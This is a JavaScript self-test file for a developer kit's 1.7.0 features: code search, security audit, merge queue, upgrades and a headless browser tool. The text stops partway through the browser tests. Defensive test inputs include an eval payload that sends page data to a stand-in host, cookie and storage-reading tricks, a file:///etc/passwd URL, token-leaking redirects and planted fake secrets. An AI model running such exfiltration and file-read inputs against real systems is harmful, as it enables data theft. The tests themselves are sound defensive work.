// SPDX-License-Identifier: Apache-2.0
// SPDX-FileCopyrightText: 2026 Vatsal Shah <https://shahvatsal.com>
// Tests for the 1.7.0 features: browser engine (browse), brain, security audit, merge queue, release channels, many-project reports,
// design / QA / security skills. Browser tests need a Chrome / Edge / Brave / Chromium on the machine (set NIYAMSUTRA_BROWSER to point at one);
// without one they are reported as skipped (counted as one pass), never as a failure.
// Run: node tests/selftest17.mjs   (also run at the end of tests/selftest.mjs)
import fs from 'node:fs';
import os from 'node:os';
import { part, seeded } from './selftest-lib.mjs';
import path from 'node:path';
import http from 'node:http';
import { spawnSync } from 'node:child_process';
import { fileURLToPath, pathToFileURL } from 'node:url';
// Tests decide for themselves when they run as an AI agent; the shell that started them must not.
for (const k of ['CLAUDECODE', 'CLAUDE_CODE_ENTRYPOINT', 'NIYAMSUTRA_AI', 'CURSOR_AGENT', 'GEMINI_CLI', 'KIRO_AGENT', 'CODEX_AGENT']) delete process.env[k];
for (const k of ['CODEX_SANDBOX', 'CODEX_THREAD_ID', 'OPENCODE', 'CLINE_ACTIVE', 'AI_AGENT']) delete process.env[k];
process.env.NIYAMSUTRA_HUMAN = '1'; // the tests play the person; pipes are not a terminal
for (const k of Object.keys(process.env)) if (/^(CI$|GITHUB_|RUNNER_)/.test(k)) delete process.env[k]; // a CI runner's own variables must not reach the test repositories

process.env.NIYAMSUTRA_INSTALL_NO_TERMINAL = '1'; // approvals here have no terminal to type into
const KIT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const env = { ...process.env }; for (const k of ['CI', 'GITHUB_ACTIONS', 'CLAUDECODE', 'CLAUDE_CODE_ENTRYPOINT', 'NIYAMSUTRA_AI', 'NIYAMSUTRA_ROOT', 'NIYAMSUTRA_HOME', 'NIYAMSUTRA_OUT', 'CURSOR_AGENT', 'GEMINI_CLI', 'KIRO_AGENT', 'CODEX_AGENT', 'NIYAMSUTRA_KIT', 'NIYAMSUTRA_GH_JS']) delete env[k];
const run = (cmd, argv, cwd, e = {}, input = '') => { const r = spawnSync(cmd, argv, { cwd, encoding: 'utf8', env: { ...env, ...e }, input, timeout: 240000 }); return { code: r.status, out: (r.stdout || '') + (r.stderr || ''), so: r.stdout || '' }; };
let pass = 0, fail = 0;
const ok = (c, name, extra = '') => { c ? pass++ : fail++; console.log(`${c ? 'ok  ' : 'FAIL'} ${name}${c ? '' : '\n' + String(extra).slice(0, 700)}`); };
const cleanup = [];
const tmp = (p) => { const d = fs.realpathSync.native(fs.mkdtempSync(path.join(os.tmpdir(), p))); cleanup.push(d); return d; };
const AGENT = { CLAUDECODE: '1' };
const groups = await import(pathToFileURL(path.join(KIT, 'tools/skill-groups.mjs')).href);
const browseMod = await import(pathToFileURL(path.join(KIT, 'payload/scripts/browse.mjs')).href);
const maskCheck = (u) => browseMod.maskUrl(u);

function proj(tools = 'claude') {
  const d = tmp('niyamsutra17-');
  const g = (...x) => run('git', x, d);
  const i = seeded('proj-' + tools, d, () => {
    g('init', '-q', '-b', 'main'); g('config', 'user.email', 'dev@example.com'); g('config', 'user.name', 'Dev One');
    fs.writeFileSync(path.join(d, 'package.json'), JSON.stringify({ name: 'demo', version: '1.2.3' }, null, 2) + '\n'); fs.writeFileSync(path.join(d, 'README.md'), '# demo\n');
    g('add', '-A'); g('commit', '-qm', 'chore: init', '--no-verify');
    const r = run(process.execPath, [path.join(KIT, 'install.mjs'), d, '--tools=' + tools, '--no-git-config', '--quiet'], d);
    g('add', '-A'); g('commit', '-qm', 'chore: install kit', '--no-verify');
    return r;
  });
  const A = (...x) => run(process.execPath, [path.join(d, '.niyamsutra/scripts/niyamsutra.mjs'), ...x], d);
  const AE = (e, ...x) => run(process.execPath, [path.join(d, '.niyamsutra/scripts/niyamsutra.mjs'), ...x], d, e);
  return { d, g, i, A, AE, has: (p) => fs.existsSync(path.join(d, p)), rd: (p) => fs.readFileSync(path.join(d, p), 'utf8'), wr: (p, t) => { fs.mkdirSync(path.dirname(path.join(d, p)), { recursive: true }); fs.writeFileSync(path.join(d, p), t); } };
}

// ---- skills, templates ----
if (part()) {
  const gx = groups.ungrouped();
  ok(gx.missing.length === 0 && gx.unknown.length === 0 && gx.duplicate.length === 0, 'every skill is in the catalog exactly once', JSON.stringify(gx));
  const sk = groups.skills();
  ok(sk.length >= 62, 'at least 62 skills (48 before 1.7.0): ' + sk.length);
  ok(sk.every((s) => s.desc.length > 20 && s.desc.length <= 260), 'every description is 20-260 characters', sk.filter((s) => s.desc.length > 260).map((s) => s.name).join());
  const need = ['browse', 'design-system', 'design-variants', 'design-to-page', 'design-review', 'newcomer-test', 'mobile-qa', 'security-audit', 'review-autofix', 'release-docs', 'eval-plan', 'brain', 'merge-train', 'upgrade'];
  ok(need.every((n) => sk.some((s) => s.short === n)), 'the 14 new skills exist', need.filter((n) => !sk.some((s) => s.short === n)).join());
  const p = proj('claude,cursor');
  ok(p.has('.claude/skills/niyamsutra-browse/SKILL.md') && p.has('.cursor/commands/niyamsutra-security-audit.md') && p.A('gen', '--check').code === 0, 'new skills reach the selected tools and gen is in sync', p.i.out);
  p.g('checkout', '-qb', 'feature/ABC-1-x');
  const made = ['design-review', 'eval-plan', 'threat-model'].map((t) => p.A('artifact', 'new', '--type', t, '--title', 'Demo ' + t, '--ticket', 'ABC-1'));
  ok(made.every((m) => m.code === 0) && fs.readdirSync(path.join(KIT, 'payload/src/templates')).length >= 31, '3 new artifact types (31 templates in all)', made.map((m) => m.out).join('\n'));
  ok(/snapshot/.test(p.rd('.claude/skills/niyamsutra-qa-explore/SKILL.md')) && /doc pdf/.test(p.rd('.claude/skills/niyamsutra-docgen/SKILL.md')) && /brain search/.test(p.rd('.claude/skills/niyamsutra-brain/SKILL.md')), 'existing skills now point to browse / pdf / brain');
}

// ---- brain ----
if (part()) {
  const p = proj('claude');
  p.wr('src/payments.js', '// charge a card and retry with backoff when the gateway is down\nexport async function chargeWithRetry(card, attempts = 5) {\n  for (let i = 0; i < attempts; i++) { try { return await gateway.charge(card); } catch (e) { await sleep(2 ** i * 100); } }\n}\n');
  p.wr('src/users.js', 'export const listUsers = () => db.query("select * from users");\nconst key = "AKIAIOSFODNN7EXAMPLE";\n');
  p.wr('docs/guide.md', '# Guide\nHow to configure the nightly report export and where files land.\n');
  p.g('add', '-A'); p.g('commit', '-qm', 'feat: add', '--no-verify');
  p.A('decision', 'add', '--title', 'Use SQLite for the cache', '--why', 'no server to run and the data is small enough');
  const idx = p.A('brain', 'index');
  ok(idx.code === 0 && /brain indexed: \d+ files/.test(idx.out), 'brain index', idx.out);
  const s1 = p.A('brain', 'search', 'retry', 'backoff', 'payment');
  ok(/src\/payments\.js:\d+/.test(s1.out.split('\n')[0]), 'brain search ranks the file about retry / backoff / payment first', s1.out);
  ok(/decision/.test(p.A('brain', 'search', 'sqlite', 'cache').out.split('\n')[0]) && /D-/.test(p.A('brain', 'search', 'sqlite', 'cache').out), 'decisions are found next to code');
  ok(/guide\.md/.test(p.A('brain', 'search', 'nightly', 'report', '--kind', 'doc').out) && !/users\.js/.test(p.A('brain', 'search', 'nightly', 'report', '--kind', 'doc').out), 'brain search --kind filters');
  const sec = p.A('brain', 'search', 'AKIAIOSFODNN7EXAMPLE', 'key');
  ok(!/AKIAIOSFODNN7EXAMPLE/.test(sec.out), 'a line that looks like a secret is never printed by brain', sec.out);
  p.wr('src/newfile.js', 'export function reconcileInvoices() { /* match ledger entries */ }\n'); p.g('add', '-A');
  ok(/newfile\.js/.test(p.A('brain', 'search', 'reconcile', 'invoices').out), 'search refreshes the index when files changed');
  ok(/files, \d+ chunks/.test(p.A('brain', 'status').out) && /Brain search guidance/.test(p.A('brain', 'guide').out) && p.A('brain', 'search').code === 1 && p.A('brain', 'search', 'x', '--kind', 'nope').code === 1, 'brain status, guide and input checks');
  p.wr('node_modules/dep/index.js', 'function zebraquartz() {}\n'); p.wr('dist/out.js', 'function zebraquartz() {}\n'); p.g('add', '-A', '-f');
  const filesOf = (o) => o.split('\n').map((l) => l.trim().split(/\s+/)[2] || '');
  ok(!filesOf(p.A('brain', 'search', 'zebraquartz').out + '\n' + p.A('brain', 'search', 'gate', 'secrets', 'report', '--limit', '30').out).some((f) => /^(node_modules|dist)\/|^\.niyamsutra\/scripts|^\.claude\/skills|^\.niyamsutra\/src\/skills/.test(f)), 'the kit\'s own scripts and node_modules are not indexed');
}

// ---- security ----
if (part()) {
  const p = proj('claude');
  p.wr('.env', 'DB_PASSWORD=hunter2hunter2\n'); p.wr('src/a.js', 'const k = "AKIAIOSFODNN7EXAMPLE";\nel.innerHTML = userInput;\nconst r = eval(code);\n'); p.g('add', '-A', '-f');
  const bad = p.A('security');
  ok(bad.code === 1 && /Secret files committed \| FAIL/.test(bad.out) && /Secrets in code \| FAIL/.test(bad.out) && /Pattern: raw HTML injection \| WARN/.test(bad.out) && /Pattern: eval/.test(bad.out) && !/AKIAIOSFODNN7EXAMPLE/.test(bad.out), 'security finds committed .env, a secret (masked), eval and innerHTML', bad.out);
  ok(p.has(`.niyamsutra/reports/security-${new Date().toISOString().slice(0, 10)}.md`), 'security writes a report file');
  const q = proj('claude');
  const good = q.A('security');
  ok(good.code === 0 && /Secrets in code \| PASS/.test(good.out) && /Vulnerability reporting policy \| WARN/.test(good.out), 'a clean project has no FAIL (missing SECURITY.md is a WARN)', good.out);
  q.A('config', 'set', 'commands.deps', 'node -e "process.exit(1)"');
  ok(q.A('security').code === 1 && /Dependency vulnerabilities \| FAIL/.test(q.A('security').out) && q.A('security', '--fast').code === 0, 'your own dependency command runs and its failure fails the report (--fast skips it)');
  let mode = 'weak';
  const srv = http.createServer((rq, rs) => { if (mode === 'good') { rs.setHeader('content-security-policy', "default-src 'self'"); rs.setHeader('x-content-type-options', 'nosniff'); rs.setHeader('referrer-policy', 'no-referrer'); rs.setHeader('permissions-policy', 'camera=()'); rs.setHeader('x-frame-options', 'DENY'); rs.setHeader('set-cookie', 's=1; HttpOnly; SameSite=Lax'); } else { rs.setHeader('server', 'Apache/2.4.1'); rs.setHeader('set-cookie', 'sid=1'); } rs.end('ok'); });
  await new Promise((r) => srv.listen(0, '127.0.0.1', r));
  const url = `http://127.0.0.1:${srv.address().port}/`;
  // spawnSync blocks the event loop and would starve the server: run the client in a child process instead
  const child = (...x) => new Promise((res) => { import('node:child_process').then(({ spawn }) => { const c = spawn(process.execPath, [path.join(q.d, '.niyamsutra/scripts/niyamsutra.mjs'), ...x], { cwd: q.d, env }); let o = ''; c.stdout.on('data', (d) => (o += d)); c.stderr.on('data', (d) => (o += d)); c.on('close', (code) => res({ code, out: o })); }); });
  const w = await child('security', '--fast', '--url', url);
  ok(/Site: Content-Security-Policy \| FAIL/.test(w.out) && /Technology disclosure/.test(w.out) && /Cookie sid \| WARN/.test(w.out) && /Clickjacking/.test(w.out), 'security --url: missing CSP is a FAIL; server banner, weak cookie and clickjacking are WARNs', w.out);
  mode = 'good';
  const g2 = await child('security', '--fast', '--url', url);
  ok(/Site: Content-Security-Policy \| PASS/.test(g2.out) && /Cookie s \| PASS/.test(g2.out) && !/\| Site: Clickjacking/.test(g2.out) && g2.code === 0, 'a site with the headers and a HttpOnly SameSite cookie passes', g2.out);
  ok((await child('security', '--fast', '--url', 'https://example.invalid/')).code === 1 && /--yes/.test((await child('security', '--fast', '--url', 'https://example.invalid/')).out), 'security --url to a remote site needs --yes');
  srv.close();
}

// ---- merge queue (fake gh) ----
if (part()) {
  const p = proj('claude');
  const db = path.join(p.d, 'fakegh.json'); const ghjs = path.join(p.d, 'fakegh.js');
  fs.writeFileSync(db, JSON.stringify({ 11: { title: 'one' }, 12: { title: 'two' }, 13: { title: 'three', fail: true }, 14: { title: 'four' } }));
  fs.writeFileSync(ghjs, `const fs=require('fs');const db='${db.replace(/\\/g, '/')}';const d=JSON.parse(fs.readFileSync(db,'utf8'));const a=process.argv.slice(2);const n=a[2];const pr=d[n];const save=()=>fs.writeFileSync(db,JSON.stringify(d));
if(a[0]==='pr'&&a[1]==='view'){if(!pr){console.error('not found');process.exit(1)}const ok=(x)=>({name:x,status:'COMPLETED',conclusion:pr.fail&&x==='Secret scan'?'FAILURE':'SUCCESS'});console.log(JSON.stringify({state:pr.merged?'MERGED':'OPEN',author:{login:'dev'},reviews:[{state:'APPROVED',author:{login:'boss'},commit:{oid:'abc'}}],statusCheckRollup:['NiyamSutra Gate','Secret scan','SAST (Semgrep)'].map(ok),isDraft:false,mergeable:'MERGEABLE',title:pr.title,headRefOid:'abc',baseRefName:'main'}));}
else if(a[0]==='pr'&&a[1]==='merge'){pr.merged=true;(d.log=d.log||[]).push('merge '+n);save();console.log('merged')}
else if(a[0]==='pr'&&a[1]==='update-branch'){(d.log=d.log||[]).push('update '+n);save();console.log('updated')}
else process.exit(2);`);
  const Q = (e, ...x) => run(process.execPath, [path.join(p.d, '.niyamsutra/scripts/niyamsutra.mjs'), 'queue', ...x], p.d, { NIYAMSUTRA_GH_JS: ghjs, ...e });
  ok(Q({}, 'list').out.includes('empty') && Q({}, 'add', 'x').code === 1, 'queue starts empty and checks the PR number');
  Q({}, 'add', '11'); Q({}, 'add', '12'); Q({}, 'add', '13'); Q({}, 'add', '14');
  ok(/1\. #11[\s\S]*2\. #12[\s\S]*3\. #13[\s\S]*4\. #14/.test(Q({}, 'list').out) && /already queued/.test(Q({}, 'add', '12').out), 'queue keeps the order and refuses duplicates');
  const dry = Q({}, 'run');
  ok(/#11[\s\S]*#12/.test(dry.out) && /dry run|NOT MERGEABLE/.test(dry.out) && JSON.parse(fs.readFileSync(db, 'utf8')).log === undefined, 'queue run without --yes merges nothing', dry.out);
  ok(Q(AGENT, 'run', '--yes').code === 1 && JSON.parse(fs.readFileSync(db, 'utf8')).log === undefined, 'queue run --yes is human-only');
  const real = Q({}, 'run', '--yes', '--wait', '1');
  const log = JSON.parse(fs.readFileSync(db, 'utf8')).log || [];
  ok(real.code === 1 && log.join() === 'merge 11,update 12,merge 12,update 13' && /#13: not merged/.test(real.out) && /1 PR\(s\) behind it stay queued/.test(real.out), 'the train merges 11 and 12 in order, updates 13 before checking it, stops at the failing PR and keeps 14 queued', real.out + log.join());
  ok(/1\. #13[\s\S]*2\. #14/.test(Q({}, 'list').out) && !/#11|#12/.test(Q({}, 'list').out), 'merged PRs leave the queue; the failing one and the rest stay');
  Q({}, 'remove', '13'); Q({}, 'clear');
  ok(Q({}, 'list').out.includes('empty'), 'remove and clear');
  const hb = (c) => run(process.execPath, [path.join(p.d, '.niyamsutra/scripts/niyamsutra.mjs'), 'hook', 'claude-bash'], p.d, {}, JSON.stringify({ tool_input: { command: 'node .niyamsutra/scripts/niyamsutra.mjs ' + c } })).code;
  ok(hb('queue run --yes') === 2 && hb('browse login http://x.test') === 2 && hb('browse reset') === 2 && hb('queue list') === 0 && hb('browse goto http://localhost:1') === 0, 'the Bash hook blocks the human-only queue / browse commands and allows the rest');
}

// ---- release channels (upgrade from a git repository) ----
if (part()) {
  const src = tmp('niyamsutra17k-');
  for (const x of ['install.mjs', 'projects.mjs', 'payload', 'migrations']) fs.cpSync(path.join(KIT, x), path.join(src, x), { recursive: true });
  const g = (...x) => run('git', x, src);
  g('init', '-q', '-b', 'main'); g('config', 'user.email', 'a@b.c'); g('config', 'user.name', 'T');
  for (const [v, tag] of [['8.0.1', 'v8.0.1'], ['8.0.5', 'v8.0.5']]) { fs.writeFileSync(path.join(src, 'payload/VERSION'), v + '\n'); g('add', '-A'); g('commit', '-qm', 'release ' + v, '--no-verify'); g('tag', tag); }
  fs.writeFileSync(path.join(src, 'payload/VERSION'), '8.9.9\n'); g('add', '-A'); g('commit', '-qm', 'main moves on', '--no-verify');
  const p = proj('claude');
  const st = p.A('upgrade', '--git', src, '--channel', 'stable', '--check');
  ok(st.code === 0 && /source: v8\.0\.5 \(newest release tag/.test(st.out) && /available 8\.0\.5/.test(st.out), 'channel stable picks the NEWEST release tag, not main', st.out);
  const mn = p.A('upgrade', '--git', src, '--channel', 'main', '--unsafe-ref', '--check');
  ok(mn.code === 0 && /default branch/.test(mn.out) && /available 8\.9\.9/.test(mn.out), 'channel main follows every merge', mn.out);
  ok(/available 8\.0\.1/.test(p.A('upgrade', '--git', src, '--ref', 'v8.0.1', '--check').out), '--ref picks an exact tag');
  ok(p.A('upgrade', '--git', src, '--channel', 'nope', '--check').code === 1, 'unknown channel is refused');
  const ua = run(process.execPath, [path.join(p.d, '.niyamsutra/scripts/niyamsutra.mjs'), 'upgrade', '--kit', KIT, '--yes'], p.d, AGENT);
  ok(ua.code === 1 && /cannot run in an AI agent shell/.test(ua.out), 'R7-001 upgrade --yes is refused in an AI agent shell', ua.out);
  const leftBefore = fs.readdirSync(os.tmpdir()).filter((x) => /^niyamsutra-kit-/.test(x)).length;
  p.A('upgrade', '--git', src, '--ref', 'v8.0.1', '--check'); p.A('upgrade', '--git', src, '--channel', 'nope', '--check');
  ok(fs.readdirSync(os.tmpdir()).filter((x) => /^niyamsutra-kit-/.test(x)).length <= leftBefore, 'R7-011 the temporary clone is removed even when the command stops with an error');
  const bare = tmp('niyamsutra17b-'); run('git', ['init', '-q', '-b', 'main'], bare); fs.cpSync(path.join(KIT, 'payload'), path.join(bare, 'payload'), { recursive: true }); fs.cpSync(path.join(KIT, 'install.mjs'), path.join(bare, 'install.mjs')); fs.writeFileSync(path.join(bare, 'payload/VERSION'), '9.0.0\n'); run('git', ['add', '-A'], bare); run('git', ['-c', 'user.email=a@b.c', '-c', 'user.name=T', 'commit', '-qm', 'x', '--no-verify'], bare);
  const nt = p.A('upgrade', '--git', bare, '--channel', 'stable', '--check');
  ok(nt.code === 1 && /no release tags/.test(nt.out), 'channel stable with no release tag says so', nt.out);
  ok(p.A('upgrade', '--git', 'https://example.invalid/kit.git', '--check').code === 1 && !/egress/.test(p.A('egress', 'list').out.replace('nothing has left', '')), 'a remote --git still needs --yes and sends nothing without it');
}

// ---- retro / health for many projects ----
if (part()) {
  const root = tmp('niyamsutra17m-');
  const mk = (name, kit) => { const d = path.join(root, name); fs.mkdirSync(d, { recursive: true }); run('git', ['init', '-q', '-b', 'main'], d); run('git', ['config', 'user.email', 'a@b.c'], d); run('git', ['config', 'user.name', 'Dev'], d); fs.writeFileSync(path.join(d, 'package.json'), '{}'); fs.writeFileSync(path.join(d, 'a.js'), 'x\n'); run('git', ['add', '-A'], d); run('git', ['commit', '-qm', 'feat: a', '--no-verify'], d); if (kit) { run(process.execPath, [path.join(KIT, 'install.mjs'), d, '--tools=claude', '--no-git-config', '--quiet'], d); run(process.execPath, [path.join(d, '.niyamsutra/scripts/niyamsutra.mjs'), 'config', 'set', 'commands.test', 'node -e "process.exit(0)"'], d); } return d; };
  mk('one', true); mk('two', true); mk('plain', false);
  const here = proj('claude');
  const r = here.A('retro', '--folder', root, '--days', '30', '--yes');
  const md = fs.existsSync(path.join(here.d, '.niyamsutra/reports/niyamsutra-retro-all.md')) ? fs.readFileSync(path.join(here.d, '.niyamsutra/reports/niyamsutra-retro-all.md'), 'utf8') : '';
  ok(r.code === 0 && /\| one \| 1 \|/.test(md) && /\| two \| 1 \|/.test(md) && /\| plain \| kit not installed/.test(md), 'retro --folder: one overview, each project measured by its own kit, projects without the kit listed', r.out + md);
  const h = here.A('health', '--folder', root, '--fast', '--yes');
  const hm = fs.existsSync(path.join(here.d, '.niyamsutra/reports/niyamsutra-health-all.md')) ? fs.readFileSync(path.join(here.d, '.niyamsutra/reports/niyamsutra-health-all.md'), 'utf8') : '';
  ok(/\| one \| 10 \/ 10/.test(hm) && /\| plain \| kit not installed/.test(hm), 'health --folder: scores per project', h.out + hm);
  ok(here.A('retro', '--folder', path.join(root, 'nope'), '--yes').code === 1, 'a missing folder is refused');
  // R7-007 / R7-008: running other projects' scripts needs --yes and a person; the report stays inside this project
  ok(here.A('retro', '--folder', root).code === 1 && /--yes/.test(here.A('retro', '--folder', root).out), 'R7-007 --folder without --yes runs nothing');
  const ag = run(process.execPath, [path.join(here.d, '.niyamsutra/scripts/niyamsutra.mjs'), 'health', '--folder', root, '--fast', '--yes'], here.d, AGENT);
  ok(ag.code === 1 && /cannot run in an AI agent shell/.test(ag.out), 'R7-007 --folder --yes is human-only', ag.out);
  ok(!fs.existsSync(path.join(root, 'niyamsutra-health-all.md')) && !fs.existsSync(path.join(root, 'niyamsutra-retro-all.md')), 'R7-008 nothing is written next to the other projects');
}

// ---- config: browse keys are human-only ----
if (part()) {
  const p = proj('claude');
  ok(p.AE(AGENT, 'config', 'set', 'browse.allowedHosts', '["evil.test"]').code === 1 && p.A('config', 'set', 'browse.allowedHosts', '["good.test"]').code === 0 && p.AE(AGENT, 'config', 'set', 'upgrade.channel', 'main').code === 1, 'browse.* and upgrade.* settings are human-only');
}

// ---- the browser engine ----
const exe = browseMod.findBrowser();
if (!part()) { /* another part runs the browser block */ } else if (!exe) ok(true, 'SKIPPED browser tests: no Chrome / Edge / Brave / Chromium found (set NIYAMSUTRA_BROWSER)');
else {
  const html = `<!doctype html><meta name="viewport" content="width=device-width,initial-scale=1"><title>Demo shop</title><h1>Welcome</h1><a href="/about">About us</a> <button id="b" onclick="document.getElementById('o').textContent='clicked!'">Press me</button><p id="o"></p>
<form onsubmit="event.preventDefault();document.getElementById('o').textContent='hello '+document.getElementById('n').value"><input id="n" placeholder="Your name"><input id="pw" type="password" placeholder="Password"><select id="s"><option>red</option><option>blue</option></select><button type="submit">Send</button></form>
<table><tr><th>Item</th><th>Price</th></tr><tr><td>Pen</td><td>2</td></tr><tr><td>Book</td><td>9</td></tr></table>
<script>console.error('boom from page');fetch('/missing.json');</script>`;
  const srv = http.createServer((rq, rs) => { rs.setHeader('content-type', 'text/html'); if (rq.url === '/about') rs.end('<title>About</title><h1>About page</h1>'); else if (rq.url === '/redir') { rs.statusCode = 302; rs.setHeader('location', 'http://niyamsutra-redirect.invalid/?leak=1'); rs.end(); } else if (rq.url === '/ext') rs.end('<title>Ext</title><a href="http://niyamsutra-link.invalid/?access_token=SECRETTOK123">leave</a>'); else if (rq.url === '/') rs.end(html); else { rs.statusCode = 404; rs.end('no'); } });
  await new Promise((r) => srv.listen(0, '127.0.0.1', r));
  const base = `http://127.0.0.1:${srv.address().port}`;
  const p = proj('claude');
  const { spawn } = await import('node:child_process');
  const B = (...x) => new Promise((res) => { const c = spawn(process.execPath, [path.join(p.d, '.niyamsutra/scripts/niyamsutra.mjs'), 'browse', ...x], { cwd: p.d, env }); let o = ''; c.stdout.on('data', (d) => (o += d)); c.stderr.on('data', (d) => (o += d)); const t = setTimeout(() => c.kill(), 180000); c.on('close', (code) => { clearTimeout(t); res({ code, out: o }); }); });
  const BE = (e, ...x) => new Promise((res) => { const c = spawn(process.execPath, [path.join(p.d, '.niyamsutra/scripts/niyamsutra.mjs'), 'browse', ...x], { cwd: p.d, env: { ...env, ...e } }); let o = ''; c.stdout.on('data', (d) => (o += d)); c.stderr.on('data', (d) => (o += d)); c.on('close', (code) => res({ code, out: o })); });
  try {
    const st = await B('start');
    ok(st.code === 0 && /browser ready/.test(st.out), 'browse start launches the system browser headless', st.out);
    const go = await B('goto', base + '/');
    ok(go.code === 0 && /^200 /.test(go.out) && /title: Demo shop/.test(go.out), 'goto a local page: status and title', go.out);
    const sn = await B('snapshot');
    ok(/untrusted DATA/.test(sn.out) && /@e1\s+a "About us"/.test(sn.out) && /button(\[submit\])? "Press me"/.test(sn.out) && /input\[password\]/.test(sn.out) && /headings: Welcome/.test(sn.out), 'snapshot: banner, numbered clickable things, headings', sn.out);
    ok((await B('fill', '#n', 'Vatsal')).code === 0 && (await B('click', 'text=Send')).code === 0 && /hello Vatsal/.test((await B('text', '#o')).out), 'fill a field, click a button by its label, read the result');
    const pw = await B('fill', '#pw', 'secret');
    ok(pw.code === 1 && /never types secrets/.test(pw.out), 'password fields are refused: the kit never types secrets', pw.out);
    ok(/clicked!/.test((await B('text', '#o')).out) === false && (await B('click', '@e2')).code === 0 && /clicked!/.test((await B('text', '#o')).out), 'click by @ref from the snapshot');
    ok((await B('select', '#s', 'blue')).code === 0, 'select an option');
    const sc = await B('scrape', 'table');
    ok(sc.code === 0 && JSON.parse(sc.out.split('\n').slice(1).join('\n'))[2][0] === 'Book', 'scrape table to JSON');
    const nav = await B('click', 'text=About us');
    ok(/page changed/.test(nav.out) && /About page/.test((await B('text')).out), 'click a link: the page changed and the new text is readable', nav.out);
    await B('goto', base + '/');
    const co = await B('console'), ne = await B('network');
    ok(/boom from page/.test(co.out) && /404 .*missing\.json/.test(ne.out), 'console errors and failed requests are recorded', co.out + ne.out);
    const shot = await B('screenshot', '--full', '--out', 'docs/full.png');
    const png = fs.existsSync(path.join(p.d, 'docs/full.png')) ? fs.readFileSync(path.join(p.d, 'docs/full.png')) : Buffer.alloc(0);
    ok(shot.code === 0 && png.slice(1, 4).toString() === 'PNG', 'full-page screenshot is a real PNG', shot.out);
    const w0 = png.readUInt32BE(16);
    await B('viewport', 'iphone');
    await B('screenshot', '--out', 'docs/phone.png');
    const ph = fs.readFileSync(path.join(p.d, 'docs/phone.png'));
    ok(ph.readUInt32BE(16) === 390 * 3 && w0 !== 390 * 3, 'viewport iphone emulates a 390 px wide phone at 3x', 'width ' + ph.readUInt32BE(16));
    await B('viewport', 'desktop');
    const pdf = await B('pdf', '--out', 'docs/page.pdf');
    ok(pdf.code === 0 && fs.readFileSync(path.join(p.d, 'docs/page.pdf')).slice(0, 4).toString() === '%PDF', 'pdf of the page', pdf.out);
    ok((await B('eval', 'document.title')).out.includes('Demo shop') && (await B('eval', 'document.cookie')).code === 1 && (await B('eval', "fetch('/x')")).code === 1 && (await B('eval', 'localStorage.x')).code === 1, 'eval works but refuses cookies, storage and requests');
    ok((await B('wait', '#o')).code === 0 && (await B('wait', '#nothing', '--timeout', '1')).code === 1 && (await B('press', 'Tab')).code === 0, 'wait and press');
    ok(/Demo shop/.test((await B('tabs')).out), 'tabs');
    // consent and URL rules
    const rm = await B('goto', 'https://example.com/');
    ok(rm.code === 1 && /--yes/.test(rm.out), 'a remote site needs --yes', rm.out);
    ok((await B('goto', 'file:///etc/passwd')).code === 1 && (await B('goto', 'javascript:alert(1)')).code === 1 && (await B('goto', 'http://user:pw@127.0.0.1/')).code === 1 && (await B('goto', 'about:blank')).code === 1, 'file:, javascript:, about: and credential URLs are refused');
    const cfgp = path.join(p.d, '.niyamsutra/niyamsutra.config.json'); const c0 = JSON.parse(fs.readFileSync(cfgp, 'utf8')); c0.browse = { allowedHosts: ['good.example'] }; fs.writeFileSync(cfgp, JSON.stringify(c0));
    const al = await B('goto', 'https://other.example/', '--yes');
    ok(al.code === 1 && /allowedHosts/.test(al.out) && !/other.example/.test(p.A('egress', 'list').out), 'browse.allowedHosts blocks other hosts before anything is sent', al.out);
    delete c0.browse; fs.writeFileSync(cfgp, JSON.stringify(c0));
    const rem = await B('goto', 'https://niyamsutra-test.invalid/', '--yes');
    ok(rem.code === 1 && /outside-review|browser -> https:\/\/niyamsutra-test\.invalid/.test(p.A('egress', 'list').out), 'a remote goto writes the egress receipt BEFORE it tries', rem.out + p.A('egress', 'list').out);
    // flows
    await B('goto', base + '/');
    await B('fill', '#n', 'Flow'); await B('click', 'text=Send');
    const fs1 = await B('flow', 'save', 'hello', '--last', '3');
    ok(fs1.code === 0 && p.has('.niyamsutra/browser-flows/hello.json'), 'flow save from the last commands', fs1.out);
    await B('goto', base + '/about');
    const fr = await B('flow', 'run', 'hello');
    ok(fr.code === 0 && /3 step\(s\) done/.test(fr.out) && /hello Flow/.test((await B('text', '#o')).out), 'flow run replays the saved steps', fr.out);
    ok(/hello/.test((await B('flow', 'list')).out) && (await B('flow', 'save', 'x y')).code === 1, 'flow list; flow names are checked');
    // R7: review findings
    const ev1 = await B('eval', "document['coo'+'kie']"), ev2 = await B('eval', "window['local'+'Storage'].tok"), ev3 = await B('eval', "(new Image().src='http://x.invalid/?'+document.title,'sent')"), ev4 = await B('eval', 'document.body.innerText.length');
    ok(ev1.code === 1 && ev2.code === 1 && ev3.code === 1 && /read-only/.test(ev1.out), 'R7-003 eval is an allow-list: string tricks for cookie, storage and requests are refused', ev1.out + ev2.out + ev3.out);
    ok(ev4.code === 0 && (await B('eval', "[...document.querySelectorAll('td')].map(e=>e.innerText).join(',')")).code === 1 && (await B('eval', "Array.from(document.querySelectorAll('td')).map(e=>e.innerText).join(',')")).code === 0, 'R7-003 reading eval still works');
    const rd = await B('goto', base + '/redir');
    ok(rd.code === 1 && /niyamsutra-redirect\.invalid/.test(rd.out) && /refused/.test(rd.out), 'R7-004 a redirect to a remote site is refused without --yes', rd.out);
    await B('goto', base + '/ext');
    const lk = await B('click', 'text=leave');
    ok(lk.code === 1 && /niyamsutra-link\.invalid/.test(lk.out) && !/^now at: http:\/\/niyamsutra-link/m.test(lk.out), 'R7-004 a link to a remote site is refused without --yes', lk.out);
    ok(!/niyamsutra-(redirect|link)/.test(p.A('egress', 'list').out), 'R7-004 nothing is logged as sent because nothing left');
    await B('goto', base + '/'); await B('fill', '#n', 'jane.doe@example.com 4111 1111 1111 1111');
    const hs = p.has('.git/niyamsutra/browse.history.jsonl') ? p.rd('.git/niyamsutra/browse.history.jsonl') : '';
    ok(!/jane\.doe|4111/.test(hs) && /\{\{value\}\}/.test(hs), 'R7-005 a fill that holds personal data is recorded as {{value}}, never the value', hs.slice(-300));
    const fl2 = await B('flow', 'save', 'leak', '--last', '2');
    ok(!/jane\.doe|4111/.test(p.has('.niyamsutra/browser-flows/leak.json') ? p.rd('.niyamsutra/browser-flows/leak.json') : ''), 'R7-005 a saved flow never holds the personal data', fl2.out);
    await B('flow', 'clear');
